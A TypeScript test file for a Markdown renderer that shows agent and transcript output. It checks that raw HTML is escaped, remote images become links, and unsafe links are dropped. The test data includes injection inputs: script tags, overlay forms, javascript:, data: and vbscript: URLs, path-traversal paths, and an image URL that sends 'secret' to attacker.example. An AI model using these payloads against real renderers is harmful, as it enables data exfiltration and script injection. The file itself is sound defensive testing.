import { describe, it, expect } from "vitest";
import { markdownToHtml, isSafeHref, isOwnArtifactImage, MARKDOWN_PURIFY_CONFIG } from "../src/timeline/markdown";

/**
 * Agent and transcript Markdown may only produce what Markdown produces: no raw
 * HTML, no remote image loads, links only to safe targets with our own rel and
 * target. This is the renderer step, before DOMPurify (which needs a DOM).
 */

const ORIGIN = "https://ll.example";
const html = (src: string) => markdownToHtml(src, ORIGIN);

describe("markdownToHtml", () => {
  it("shows raw HTML as text — no form, style, script or target from the content", () => {
    const out = html(
      'Hi <form action="https://x.example"><input name=p><button>go</button></form>\n\n' +
        '<div style="position:fixed;inset:0">overlay</div>\n\n<a href="https://x.example" target="_top">t</a> <script>alert(1)</script>',
    );
    expect(out).not.toMatch(/<(form|input|button|div|script|a href="https:\/\/x\.example" target="_top")/);
    expect(out).toContain("&lt;form");
    expect(out).toContain("&lt;div style=");
  });

  it("does not load a remote image: it becomes a link reading 'image: <url>'", () => {
    const out = html("![x](https://attacker.example/?d=secret)");
    expect(out).not.toContain("<img");
    expect(out).toContain('href="https://attacker.example/?d=secret"');
    expect(out).toContain("image: https://attacker.example/?d=secret");
  });

  it("renders an image from this harness's own artifact route", () => {
    expect(html("![shot](/admin/api/public/artifacts/o/r/k/shot.png)")).toContain('<img src="/admin/api/public/artifacts/o/r/k/shot.png" alt="shot"');
    expect(html(`![s](${ORIGIN}/admin/api/public/artifacts/o/r/k/s.png)`)).toContain("<img");
    expect(html("![s](https://other.example/admin/api/public/artifacts/o/r/k/s.png)")).not.toContain("<img");
    expect(html("![s](/elsewhere/s.png)")).not.toContain("<img");
  });

  it("gives every link rel=noopener noreferrer, and drops a javascript: target", () => {
    const ok = html("[docs](https://docs.example/a)");
    expect(ok).toContain('rel="noopener noreferrer"');
    expect(ok).toContain('target="_blank"');
    const bad = html("[click](javascript:alert(1)) and [x](java\tscript:alert(1)) and [d](data:text/html,hi)");
    expect(bad).not.toMatch(/href=/);
    expect(bad).toContain("click");
  });
});

describe("helpers", () => {
  it("isSafeHref accepts http(s), mailto and relative URLs only", () => {
    for (const ok of ["https://a.example", "http://a", "mailto:x@y", "/admin/x", "#frag", "rel/path"]) expect(isSafeHref(ok)).toBe(true);
    for (const bad of ["javascript:x", " JavaScript:x", "java\nscript:x", "data:x", "vbscript:x", "//evil.example"]) expect(isSafeHref(bad)).toBe(false);
  });

  it("isOwnArtifactImage needs this origin and an artifact path", () => {
    expect(isOwnArtifactImage("/admin/api/artifacts/o/r/k/d.png", ORIGIN)).toBe(true);
    expect(isOwnArtifactImage("https://evil.example/admin/api/artifacts/x", ORIGIN)).toBe(false);
    expect(isOwnArtifactImage("/admin/api/public/artifacts/../../evil", ORIGIN)).toBe(false);
  });

  it("DOMPurify runs with no style attribute and no form elements", () => {
    expect(MARKDOWN_PURIFY_CONFIG.FORBID_ATTR).toContain("style");
    for (const tag of ["form", "input", "button", "style", "iframe"]) expect(MARKDOWN_PURIFY_CONFIG.FORBID_TAGS).toContain(tag);
  });
});
